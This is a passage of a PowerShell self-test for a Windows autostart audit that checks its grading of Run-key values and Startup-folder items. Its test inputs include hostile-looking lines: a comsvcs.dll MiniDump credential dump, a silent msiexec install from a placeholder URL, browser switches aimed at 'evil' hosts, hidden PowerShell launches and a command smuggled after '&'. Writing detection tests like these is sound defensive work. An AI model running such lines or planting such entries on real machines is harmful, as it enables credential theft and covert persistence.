        $rr = RunOne '"" C:\Users\Public\x.exe' 'HKCU'
        T 'Run: quotation marks followed by a command are graded as a command' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])

        # ---- the review of the final tree (2026-12-12): each finding pinned ----
        # The audit's own resume entry: that exact name and command, in HKCU's
        # RunOnce, is listed as the audit's; anything less exact is graded.
        Add-File 'C:\Users\me\Desktop\doze_sec\doze_sec.bat' 'unsigned'
        $ownE = @(@{ Hive = 'HKCU'; Once = $true; Name = '*doze_sec_resume'; Raws = @('"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume', '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume -noAdmin') })
        function OwnRep { param([string]$Name, [string]$Raw, [string]$Hive = 'HKCU', [bool]$Once = $true)
            $sub = 'Software\Microsoft\Windows\CurrentVersion\Run'; if ($Once) { $sub += 'Once' }
            return (Get-RunReport -Keys @(@{ Key = ($Hive + '\' + $sub); Hive = $Hive; Once = $Once; State = 'ok'; Values = @(@{ Name = $Name; Raw = $Raw; Kind = 'String' }) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -ProfileRoot 'C:\Users\me' -Elevated $true -Own $ownE)
        }
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume'
        T 'Run: the audit''s own resume entry (exact name and command, HKCU RunOnce) is listed as its own, never raised' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch "^\[INFO\] Run value '\*doze_sec_resume' .* is this audit's own resume entry" -and [string]$rr.Lines[-1] -cmatch ', 1 this audit''s own\.\z') (@($rr.Lines) -join ' | ')
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume -noAdmin'
        T 'Run: the noAdmin bat''s resume command (-resume -noAdmin) is the audit''s own too' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch "is this audit's own resume entry") ([string]$rr.Lines[0])
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume & C:\ProgramData\x.exe'
        T 'Run: the resume entry''s name with another command is graded, not listed as the audit''s' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])
        $rr = OwnRep '*other_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume'
        T 'Run: the resume entry''s command under another name is graded, not listed as the audit''s' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume' 'HKLM'
        T 'Run: the resume entry in HKLM''s RunOnce (the bat never writes there) is graded' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])
        $rr = OwnRep '*doze_sec_resume' '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume' 'HKCU' $false
        T 'Run: the resume entry in the Run key (not RunOnce) is graded' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])

        # "Plain switches" means plain: no value, no word after a switch, and
        # none of the switches that weaken a browser or open it to a program.
        Add-File 'C:\Program Files\Google\Chrome\Application\chrome.exe' 'google'
        Add-File 'C:\Users\me\AppData\Local\Programs\Microsoft VS Code\Code.exe' 'mscorp'
        Add-File 'C:\Users\me\AppData\Local\cloudflared\cloudflared.exe' 'vendor'
        Add-File 'C:\Program Files\WindowsApps\Microsoft.WindowsTerminal_1.0.0.0_x64__8wekyb3d8bbwe\wt.exe' 'mscorp'
        $edgeX = '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"'
        foreach ($c in @(
                @('HKCU', ($edgeX + ' --headless --disable-gpu-sandbox --gpu-launcher=evil')),
                @('HKLM', ($edgeX + ' --headless --disable-gpu-sandbox --gpu-launcher=evil')),
                @('HKCU', ($edgeX + ' --remote-debugging-port=9222')),
                @('HKCU', ($edgeX + ' --headless')),
                @('HKCU', ($edgeX + ' -no-sandbox')),
                @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" --gpu-launcher=evil'),
                @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" --proxy-server=evilhost'),
                @('HKCU', '"C:\Users\me\AppData\Local\Programs\Microsoft VS Code\Code.exe" --inspect-extensions=9333'),
                @('HKCU', '"C:\Users\me\AppData\Local\cloudflared\cloudflared.exe" --no-autoupdate tunnel --no-tls-verify run --token=abc'),
                @('HKCU', '"C:\Program Files\WindowsApps\Microsoft.WindowsTerminal_1.0.0.0_x64__8wekyb3d8bbwe\wt.exe" --maximized powershell -WindowStyle Hidden'),
                @('HKCU', '"C:\Program Files\WindowsApps\Microsoft.WindowsTerminal_1.0.0.0_x64__8wekyb3d8bbwe\wt.exe" --focus cmd'))) {
            $rr = RunOne $c[1] $c[0]
            T "Run ($($c[0])): a value or a word, or a switch that weakens a browser, is not a plain switch: $($c[1])" ($rr.Sev -eq 'WARNING' -or $rr.Sev -eq 'CRITICAL') ([string]$rr.Lines[0])
        }
        $rr = RunOne '"C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window' 'HKCU'
        T 'Run: Chrome handed one plain switch is still listed [INFO]' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] ') ([string]$rr.Lines[0])

        # rundll32, regsvr32 and msiexec are Microsoft tools in System32: named
        # from a Run key whatever they are handed (the owner's rule), and
        # Active Setup's table clears nothing here.
        Add-File 'C:\Program Files\Vendor\signed.dll' 'vendor'
        Add-File 'C:\Program Files\Vendor\setup.msi' 'vendor'
        Add-File 'C:\Windows\System32\user32.dll' 'ms'
        Add-File 'C:\Windows\System32\comsvcs.dll' 'ms'
        Add-File 'C:\Program Files (x86)\Microsoft\Edge\Application\120.0.0.0\Installer\setup.exe' 'mscorp'
        foreach ($c in @('C:\Windows\System32\rundll32.exe "C:\Program Files\Vendor\signed.dll",Start', 'rundll32 user32.dll,LockWorkStation',
                         'rundll32.exe comsvcs.dll,MiniDump 624 C:\Users\me\x.dmp full', 'C:\Windows\System32\regsvr32.exe /s "C:\Program Files\Vendor\signed.dll"',
                         'C:\Windows\System32\msiexec.exe /i "C:\Program Files\Vendor\setup.msi" /qn', 'C:\Windows\System32\msiexec.exe /x {11111111-2222-3333-4444-555555555555} /qn')) {
            $rr = RunOne $c 'HKLM'
            T "Run: a Microsoft tool in System32 is raised whatever it is handed: $c" ($rr.Sev -eq 'WARNING' -or $rr.Sev -eq 'CRITICAL') ([string]$rr.Lines[0])
        }
        $rr = RunOne 'C:\Windows\System32\ie4uinit.exe -UserConfig' 'HKCU'
        T 'Run: ie4uinit (Windows'' own, in System32) is a Microsoft program with no Run-key use: a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        foreach ($c in @('C:\Windows\System32\ie4uinit.exe -UserConfig', 'C:\Windows\System32\rundll32.exe C:\Windows\System32\iesetup.dll,IEHardenUser',
                         '"C:\Program Files (x86)\Microsoft\Edge\Application\120.0.0.0\Installer\setup.exe" --configure-user-settings --verbose-logging --system-level --msedge',
                         'regsvr32.exe /s /n /i:/UserInstall C:\Windows\System32\themeui.dll')) {
            $rr = RunOne $c 'HKCU'
            T "Run: an Active Setup line Windows keeps is not [OK] in a Run key: $c" ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        }

        # A copy under another name: PowerShell 7 (built as pwsh.dll) is a
        # script host; any Microsoft program not built under its own name, and
        # Office or a build tool, is never "one of Microsoft's applications".
        Add-File 'C:\Users\me\AppData\Local\x\updater.exe' 'mscorp' '' 'pwsh.dll'
        Add-File 'C:\Program Files\Acme\build.exe' 'mscorp' '' 'MSBuild.exe'
        Add-File 'C:\Program Files\Acme\helper2.exe' 'mscorp' '' 'ms-teams.exe'
        Add-File 'C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE' 'mscorp'
        Add-File 'C:\Program Files\Git\git-bash.exe' 'vendor'
        Add-File 'C:\Program Files\Git\usr\bin\mintty.exe' 'vendor'
        Add-File 'C:\Users\me\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\invoice.exe' 'vendor'
        foreach ($c in @(@('HKCU', '"C:\Users\me\AppData\Local\x\updater.exe" -WindowStyle Hidden'), @('HKLM', '"C:\Program Files\Acme\build.exe" /nologo'), @('HKLM', '"C:\Program Files\Acme\helper2.exe" /s'),
                         @('HKCU', '"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE" /q /n /mAutoRun'),
                         @('HKCU', '"C:\Program Files\Git\git-bash.exe" --hide'), @('HKCU', '"C:\Program Files\Git\usr\bin\mintty.exe" -w hide'),
                         @('HKCU', '"C:\Users\me\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\AB12CD34\invoice.exe" /s'))) {
            $rr = RunOne $c[1] $c[0]
            T "Run ($($c[0])): named, not listed: $($c[1])" ($rr.Sev -eq 'WARNING' -or $rr.Sev -eq 'CRITICAL') ([string]$rr.Lines[0])
        }
        $rr = RunOne '"C:\Users\me\AppData\Local\x\updater.exe" -WindowStyle Hidden' 'HKCU'
        T 'Run: a renamed PowerShell 7 (built as pwsh.dll) reads as a script host' ([string]$rr.Lines[0] -cmatch 'runs a script host') ([string]$rr.Lines[0])

        # A %variable%: a plain-text value holding one, or one Windows does not
        # set for every account, is read by hand.
        $rr = RunOne '%windir%\system32\SecurityHealthSystray.exe' 'HKLM' 'String'
        T 'Run: a plain-text value (REG_SZ) holding a %variable% is a WARNING, never [OK]' ($rr.Sev -eq 'WARNING' -and [string]$rr.Lines[0] -cmatch 'is a plain-text value \(REG_SZ\) holding a %variable%') ([string]$rr.Lines[0])
        $rr = RunOne '%OUTDIR%\x.exe' 'HKCU' 'ExpandString'
        T 'Run: a %variable% Windows does not set for every account is not filled in from the audit''s own environment' ($rr.Sev -eq 'WARNING' -and [string]$rr.Lines[0] -cmatch 'names %outdir%, which is not a variable Windows sets') ([string]$rr.Lines[0])
        T 'Run: a cache folder in AppData (Outlook''s attachments) is not this account''s software' (-not (Test-OwnAppData 'C:\Users\me\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\x\a.exe' (Get-AsciiFold 'C:\Users\me'))) ''

        # ---- the re-review (2026-12-12): each finding pinned ----
        T 'Run: new Outlook''s attachment folder is not this account''s software either' (-not (Test-OwnAppData 'C:\Users\me\AppData\Local\Microsoft\Olk\Attachments\x\a.exe' (Get-AsciiFold 'C:\Users\me'))) ''
        Add-File 'C:\Program Files\Mozilla Firefox\firefox.exe' 'vendor'
        foreach ($c in @(@('HKLM', '"C:\Program Files\Mozilla Firefox\firefox.exe" --remote-debugging-port'), @('HKCU', '"C:\Program Files\Mozilla Firefox\firefox.exe" --marionette'),
                         @('HKCU', '"C:\Program Files\Mozilla Firefox\firefox.exe" -start-debugger-server'),
                         @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window --ignore-certificate-errors'),
                         @('HKCU', ($edgeX + ' --no-startup-window --silent-debugger-extension-api')),
                         @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" /prefetch:C:\ProgramData\x'),
                         @('HKCU', '"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe" --inspect-brk-node'),
                         @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window --extensions-on-chrome-urls'),
                         @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window --disable-client-side-phishing-detection'),
                         @('HKCU', '"C:\Program Files\Google\Chrome\Application\chrome.exe" --safebrowsing-disable-download-protection'))) {
            $rr = RunOne $c[1] $c[0]
            $lastTok = ([string]$c[1] -csplit ' ')[-1]
            T "Run ($($c[0])): a switch that opens a browser to another program is not plain, and the line names it: $($c[1])" (($rr.Sev -eq 'WARNING' -or $rr.Sev -eq 'CRITICAL') -and ([string]$rr.Lines[0]).Contains('(' + $lastTok + ')')) ([string]$rr.Lines[0])
        }
        # Chromium's own autostart lines (RECALLED: Chrome and older Edge end
        # them in /prefetch:<digit>) stay listed.
        $rr = RunOne '"C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window /prefetch:5' 'HKCU'
        T 'Run: Chrome''s autostart line ending in /prefetch:5 is listed [INFO]' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] ') ([string]$rr.Lines[0])
        $rr = RunOne ($edgeX + ' --no-startup-window --win-session-start /prefetch:5') 'HKCU'
        T 'Run: Edge''s autostart line ending in /prefetch:5 is listed [INFO]' ($rr.Sev -eq 'OK' -and [string]$rr.Lines[0] -cmatch '^\[INFO\] ') ([string]$rr.Lines[0])
        # When only the arguments or the built-in name keep one of Microsoft's
        # applications off the list, the line says which.
        $rr = RunOne ($edgeX + ' --gpu-launcher=evil') 'HKCU'
        T 'Run: Edge handed a value names the value it could not account for' ($rr.Sev -eq 'WARNING' -and [string]$rr.Lines[0] -cmatch 'hands msedge\.exe \(signed by Microsoft Corporation\) something this check cannot account for \(--gpu-launcher=evil\)') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Program Files\Acme\helper2.exe" /s' 'HKLM'
        T 'Run: one of Microsoft''s programs under another name says what it was built as' ($rr.Sev -eq 'WARNING' -and [string]$rr.Lines[0] -cmatch "which was built as 'ms-teams\.exe', not under the name it carries") ([string]$rr.Lines[0])
        # The audit's own entry is a plain-text value, as the bats write it.
        $rr = (Get-RunReport -Keys @(@{ Key = 'HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce'; Hive = 'HKCU'; Once = $true; State = 'ok'; Values = @(@{ Name = '*doze_sec_resume'; Raw = '"C:\Users\me\Desktop\doze_sec\doze_sec.bat" -resume'; Kind = 'ExpandString' }) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -ProfileRoot 'C:\Users\me' -Elevated $true -Own $ownE)
        T 'Run: the resume entry stored as another kind than the bats write is graded, not listed as the audit''s' ($rr.Sev -ne 'OK') ([string]$rr.Lines[0])

        # ---- Startup folders (-Part Startup) ----
        # (Named $stR, never $sr: names ignore case, and $SR is this
        # self-test's Windows folder -- the first draft overwrote it.)
        $stUser = 'C:\Users\me\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'
        $stCommon = 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup'
        function StRep { param([object[]]$Items, [string]$Scope = 'user', [string]$State = 'ok', [bool]$Elev = $true, [string]$Folder = '')
            if ($Folder.Length -eq 0) { $Folder = $stUser; if ($Scope -ceq 'common') { $Folder = $stCommon } }
            return (Get-StartupReport -Folders @(@{ Path = $Folder; Scope = $Scope; State = $State; Error = 'Access is denied.'; Items = @($Items) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -ProfileRoot 'C:\Users\me' -Elevated $Elev)
        }
        function StLnk { param([string]$Target, [string]$ArgText = '', [string]$Scope = 'user')
            return (StRep @(@{ Name = 'dz.lnk'; Kind = 'lnk'; Target = $Target; Args = $ArgText; Path = 'C:\x\dz.lnk' }) $Scope)
        }
        # The same command reads the same as a shortcut in a Startup folder
        # as it does as a Run value: this account's folder as HKCU's Run key,
        # the all-users folder as HKLM's. Every quoted hostile line.
        $stPairs = 0
        foreach ($h in (@($hostile) + @($crit))) {
            $m = [regex]::Match([string]$h[0], '^"([^"]+)"[ \t]*(.*)\z')
            if (-not $m.Success) { continue }
            foreach ($pr in @(@('user', 'HKCU'), @('common', 'HKLM'))) {
                $stR = StLnk $m.Groups[1].Value $m.Groups[2].Value $pr[0]
                $rr = RunOne ([string]$h[0]) $pr[1]
                $stPairs++
                T "Startup ($($pr[0])) grades a shortcut to '$(Show $h[0])' as Run ($($pr[1])) does" ($stR.Sev -ceq $rr.Sev -and ([string]$stR.Lines[0] -cmatch '^\[(INFO|OK)\] ') -eq ([string]$rr.Lines[0] -cmatch '^\[(INFO|OK)\] ')) ("startup: " + [string]$stR.Lines[0] + " | run: " + [string]$rr.Lines[0])
            }
        }
        T 'Startup: the hostile tables hold quoted lines to re-run as shortcuts (at least 60 pairs)' ($stPairs -ge 60) ("pairs: $stPairs")
        # The census, as shortcuts.
        foreach ($c in @(@('C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe', '-File C:\Users\Public\x.ps1', 'CRITICAL'),
                         @('C:\Windows\System32\wscript.exe', 'C:\ProgramData\dz\x.vbs', 'WARNING'),
                         @('C:\Windows\System32\rundll32.exe', 'C:\ProgramData\dz\x.dll,Start', 'WARNING'),
                         @('C:\Windows\System32\msiexec.exe', '/i https://example.invalid/x.msi /qn', 'WARNING'),
                         @('C:\ProgramData\dz\agent.exe', '--silent', 'WARNING'))) {
            $stR = StLnk $c[0] $c[1]
            T "Startup: a shortcut to $($c[0]) $($c[1]) is raised (at least $($c[2]))" (($stR.Sev -eq 'CRITICAL') -or ($stR.Sev -eq 'WARNING' -and $c[2] -ceq 'WARNING')) ([string]$stR.Lines[0])
        }
        # What ordinary machines keep: listed, never raised and never [OK].
        $stR = StLnk 'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe' '--no-startup-window'
        T 'Startup: a shortcut to Edge with a plain switch is listed [INFO]' ($stR.Sev -eq 'OK' -and [string]$stR.Lines[0] -cmatch '^\[INFO\] Startup item ''dz\.lnk'' in ') ([string]$stR.Lines[0])
        Add-File 'C:\Program Files\Microsoft SDKs\Service Fabric\Tools\ServiceFabricLocalClusterManager\ServiceFabricLocalClusterManager.exe' 'mscorp'
        $stR = StLnk 'C:\Program Files\Microsoft SDKs\Service Fabric\Tools\ServiceFabricLocalClusterManager\ServiceFabricLocalClusterManager.exe' '' 'common'
        T 'Startup: the runner''s own item (Service Fabric''s shortcut, measured) is listed [INFO] in the all-users folder' ($stR.Sev -eq 'OK' -and [string]$stR.Lines[0] -cmatch '^\[INFO\] ' -and [string]$stR.Lines[-1] -cmatch '^\[OK\] Startup folders: 1 item\(s\) graded, none raised -- 1 listed') (@($stR.Lines) -join ' | ')
        $stR = StLnk 'C:\Users\me\AppData\Roaming\Spotify\Spotify.exe' '/minimized'
        T 'Startup: a signed program in this account''s own AppData, from its own folder, is listed [INFO]' ($stR.Sev -eq 'OK' -and [string]$stR.Lines[0] -cmatch '^\[INFO\] ') ([string]$stR.Lines[0])
        $stR = StLnk 'C:\Users\me\AppData\Roaming\Spotify\Spotify.exe' '/minimized' 'common'
        T 'Startup: the same shortcut in the all-users folder (every user''s sign-in) is a WARNING' ($stR.Sev -eq 'WARNING') ([string]$stR.Lines[0])
        $stR = StLnk 'C:\Windows\System32\notepad.exe'
        T 'Startup: a shortcut to a Windows tool in System32 is a WARNING (Microsoft tools there are named)' ($stR.Sev -eq 'WARNING') ([string]$stR.Lines[0])
        Add-File ($stUser + '\helper.exe') 'vendor'
        $stR = StLnk ($stUser + '\helper.exe') '/s'
        T 'Startup: a shortcut to a signed program kept inside the Startup folder itself is a WARNING, not this account''s software' ($stR.Sev -eq 'WARNING') ([string]$stR.Lines[0])
        T 'Startup: the Startup folder is not "own AppData"' (-not (Test-OwnAppData ($stUser + '\helper.exe') (Get-AsciiFold 'C:\Users\me'))) ''
        # A program or script placed directly in the folder (owner's rule).
        $stR = StRep @(@{ Name = 'helper.exe'; Kind = 'file'; Path = ($stUser + '\helper.exe') })
        T 'Startup: a signed program placed directly in a Startup folder is a WARNING that says installers place shortcuts' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'placed directly in a Startup folder' -and @($stR.Hits).Count -eq 1) ([string]$stR.Lines[0])
        $stR = StRep @(@{ Name = 'x.vbs'; Kind = 'file'; Path = ($stUser + '\x.vbs') })
        T 'Startup: a script placed directly in a Startup folder is a WARNING' ($stR.Sev -eq 'WARNING') ([string]$stR.Lines[0])
        Add-File 'C:\Users\Public\dz\Startup\helper.exe' 'vendor'
        $stR = StRep @(@{ Name = 'helper.exe'; Kind = 'file'; Path = 'C:\Users\Public\dz\Startup\helper.exe' }) 'user' 'ok' $true 'C:\Users\Public\dz\Startup'
        T 'Startup: a program placed in a Startup folder under a staging path is CRITICAL' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        # Internet shortcuts (owner's rule): named, the address printed; a
        # file: or network address graded as a path too.
        $stR = StRep @(@{ Name = 'deal.url'; Kind = 'url'; Url = 'https://example.invalid/deal'; Path = ($stUser + '\deal.url') })
        T 'Startup: an Internet shortcut to a web page is a WARNING that prints its address' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'is an Internet shortcut: Windows opens its address .* -- https://example\.invalid/deal --') ([string]$stR.Lines[0])
        $stR = StRep @(@{ Name = 'x.url'; Kind = 'url'; Url = 'file:///C:/Users/Public/x.exe'; Path = ($stUser + '\x.url') })
        T 'Startup: an Internet shortcut to a file in a staging folder is CRITICAL' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        $before = $script:opened.Count
        $stR = StRep @(@{ Name = 'y.url'; Kind = 'url'; Url = 'file://server/share/x.exe'; Path = ($stUser + '\y.url') }, @{ Name = 'z.url'; Kind = 'url'; Url = '\\server\share\x.exe'; Path = ($stUser + '\z.url') })
        $newly = @(); if ($script:opened.Count -gt $before) { $newly = @($script:opened.GetRange($before, $script:opened.Count - $before)) }
        T 'Startup: an Internet shortcut to a network path is a WARNING, and the path is never opened' ($stR.Sev -eq 'WARNING' -and @($newly | Where-Object { ([string]$_).StartsWith('\\', [StringComparison]::Ordinal) }).Count -eq 0) ((@($stR.Lines) -join ' | ') + ' opened: ' + ($newly -join ', '))
        # Items that cannot be read.
        $stR = StLnk ''
        T 'Startup: a shortcut whose target cannot be read (an advertised shortcut) is a WARNING that says so' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'is a shortcut whose target this check could not read') ([string]$stR.Lines[0])
        $stR = StRep @(@{ Name = 'bad.lnk'; Kind = 'unreadable'; Why = 'The shortcut is corrupt.'; Path = ($stUser + '\bad.lnk') })
        T 'Startup: an item that could not be read is a WARNING that names why' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'could not be read \(The shortcut is corrupt\.\)') ([string]$stR.Lines[0])
        $stR = StRep @(@{ Name = 'desktop.ini'; Kind = 'file'; Path = ($stUser + '\desktop.ini'); HiddenSystem = $true })
        T 'Startup: desktop.ini, hidden and system as Windows writes it, is folder metadata: a folder holding only it has no item' ($stR.Sev -eq 'OK' -and [string]$stR.Lines[0] -cmatch '^\[INFO\] Startup folders: no item was found') (@($stR.Lines) -join ' | ')
        foreach ($dn in @('desktop.ini', 'Desktop.INI', "desk'top.ini", ' desktop.ini', ("desktop.ini" + [char]9), ("desktop.ini" + [char]1))) {
            $hsd = $false; if ($dn -ceq 'Desktop.INI') { $hsd = $true }
            $stR = StRep @(@{ Name = $dn; Kind = 'file'; Path = ($stUser + '\x.ini'); HiddenSystem = $hsd })
            $want = 'WARNING'; if ($hsd) { $want = 'OK' }
            T "Startup: an item named '$(Show $dn)' (hidden and system: $hsd) is skipped only when it is exactly desktop.ini, hidden and system" ($stR.Sev -ceq $want) (@($stR.Lines) -join ' | ')
        }
        # A name that only CLEANS to desktop.ini (an apostrophe, a leading
        # space, a control character) is graded even when hidden and system.
        foreach ($dn in @("desk'top.ini", ' desktop.ini', ("desktop.ini" + [char]1))) {
            $stR = StRep @(@{ Name = $dn; Kind = 'file'; Path = ($stUser + '\x.ini'); HiddenSystem = $true })
            T "Startup: a hidden, system item named '$(Show $dn)' is graded: only the exact name desktop.ini is metadata" ($stR.Sev -eq 'WARNING') (@($stR.Lines) -join ' | ')
        }
        $stR = StRep @(@{ Name = "it's.vbs"; Kind = 'file'; Path = ($stUser + '\x.vbs') })
        T 'Startup: an apostrophe in an item name cannot end the quoted label' ([string]$stR.Lines[0] -cmatch "^\[WARNING\] Startup item 'its\.vbs' in ") ([string]$stR.Lines[0])
        $lotsS = @(); foreach ($i in 1..515) { $lotsS += @{ Name = "s$i.lnk"; Kind = 'lnk'; Target = 'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe'; Args = '--no-startup-window'; Path = "C:\x\s$i.lnk" } }
        $stR = StRep $lotsS
        T 'Startup: more items than any Windows keeps are a raised gap for the rest, and no all-clear is said' ($stR.Gap -eq 'WARNING' -and @($stR.Lines | Where-Object { $_ -cmatch '^\[WARNING\] Startup folder check NOT performed for 3 item\(s\)' }).Count -eq 1 -and @($stR.Lines | Where-Object { $_ -cmatch '^\[OK\] Startup folders' }).Count -eq 0) ([string]$stR.Lines[-1])
        # Folders that could not be read.
        $stR = StRep @() 'common' 'denied' $false
        T 'Startup: a standard-user token refused the all-users folder is a counted deferral, not a gap' ($stR.Deferred -eq 1 -and $stR.Gap -eq 'OK' -and [string]$stR.Lines[0] -cmatch '^\[DEFERRED - ADMIN REQUIRED\] Startup folders: ') (@($stR.Lines) -join ' | ')
        $stR = StRep @() 'common' 'denied' $true
        T 'Startup: an administrator refused the all-users folder is a raised gap, and no closing line is said' ($stR.Deferred -eq 0 -and $stR.Gap -eq 'WARNING' -and @($stR.Lines).Count -eq 1 -and [string]$stR.Lines[0] -cmatch '^\[WARNING\] Startup folder check NOT performed') (@($stR.Lines) -join ' | ')
        $stR = StRep @() 'user' 'denied' $false
        T 'Startup: this account refused its OWN Startup folder is a raised gap even on a standard-user token' ($stR.Deferred -eq 0 -and $stR.Gap -eq 'WARNING') (@($stR.Lines) -join ' | ')
        $stR = StRep @() 'user' 'notlocal'
        T 'Startup: a redirected Startup folder (not a local fixed drive) is a raised gap that says it was not opened' ($stR.Gap -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'not on a local fixed drive') (@($stR.Lines) -join ' | ')
        $stR = StRep @() 'user' 'reparse'
        T 'Startup: a Startup folder reached through a link is a raised gap' ($stR.Gap -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'reached through a link') (@($stR.Lines) -join ' | ')
        $stR = StRep @() 'user' 'nokey'
        T 'Startup: a Startup folder that is not there is skipped, not a gap' ($stR.Gap -eq 'OK' -and $stR.Sev -eq 'OK') (@($stR.Lines) -join ' | ')
        $stR = Get-StartupReport -Folders @(@{ Path = $stUser; Scope = 'user'; State = 'ok'; Items = @(@{ Name = 'a.lnk'; Kind = 'lnk'; Target = 'C:\Windows\System32\SecurityHealthSystray.exe'; Args = ''; Path = 'C:\x\a.lnk' }) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot '' -SystemDrive '' -ProfileRoot 'C:\Users\me'
        T 'Startup: a fault inside the check on one item is a WARNING on that item, never a clean line and never no line' ($stR.Sev -eq 'WARNING' -and @($stR.Lines).Count -eq 1 -and [string]$stR.Lines[0] -cmatch "^\[WARNING\] Startup item 'a\.lnk' in .* could not be graded") (@($stR.Lines) -join ' | ')

        # ---- the review of the Startup part (2026-12-12): each finding pinned ----
        function StItem { param([hashtable]$Item, [string]$Scope = 'user', [string]$Shell = '', [string]$Folder = '')
            if ($Folder.Length -eq 0) { $Folder = $stUser; if ($Scope -ceq 'common') { $Folder = $stCommon } }
            return (Get-StartupReport -Folders @(@{ Path = $Folder; Scope = $Scope; State = 'ok'; Items = @($Item); Shell = $Shell }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -ProfileRoot 'C:\Users\me' -Elevated $true)
        }
        $edgeT = 'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe'
        $stR = StItem @{ Name = 'x.lnk'; Kind = 'unreadable'; Why = 'a link or a cloud placeholder, which this audit does not open'; Path = ($stUser + '\x.lnk') }
        T 'Startup: an item that is a link or a cloud placeholder is a WARNING that says it was not opened' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'a link or a cloud placeholder, which this audit does not open') ([string]$stR.Lines[0])
        $stR = StRep @() 'user' 'ok' $true
        $stR = Get-StartupReport -Folders @(@{ Path = $stUser; Scope = 'user'; State = 'ok'; Items = @(@{ Name = 'a.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; Path = 'C:\x\a.lnk' }); More = $true }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:' -ProfileRoot 'C:\Users\me' -Elevated $true
        T 'Startup: a folder the reader stopped early in (more items than any Windows keeps) is a raised gap, and no all-clear is said' ($stR.Gap -eq 'WARNING' -and @($stR.Lines | Where-Object { $_ -cmatch 'NOT performed for the items past the first' }).Count -eq 1 -and @($stR.Lines | Where-Object { $_ -cmatch '^\[OK\] Startup folders' }).Count -eq 0) (@($stR.Lines) -join ' | ')
        # Internet shortcuts: the address in any spelling the shell decodes.
        foreach ($u in @('file:///C:/Users%5CPublic/x.exe', 'file:///C:/Users/Publi%63/x.exe', 'C:\Users\Public\x.exe', 'file:///c:/users/public/x.exe')) {
            $stR = StItem @{ Name = 'u.url'; Kind = 'url'; Url = $u; Path = ($stUser + '\u.url') }
            T "Startup: an Internet shortcut to a staging folder spelled '$u' is CRITICAL, and the line keeps the address" ($stR.Sev -eq 'CRITICAL' -and [string]$stR.Lines[0] -cmatch 'is an Internet shortcut to a file in a staging folder' -and ([string]$stR.Lines[0]).Contains($u)) ([string]$stR.Lines[0])
        }
        T 'Startup: %XX decodes the way the shell decodes it' ((Get-PercentDecoded 'C:/Users%5CPubli%63/a%20b%2') -ceq 'C:/Users\Public/a b%2') (Get-PercentDecoded 'C:/Users%5CPubli%63/a%20b%2')
        # A target that is not a program opens through its file association.
        Add-File 'C:\Program Files\Vendor\signed.msi' 'vendor'
        Add-File 'C:\Program Files\Vendor\notes.pdf' 'vendor'
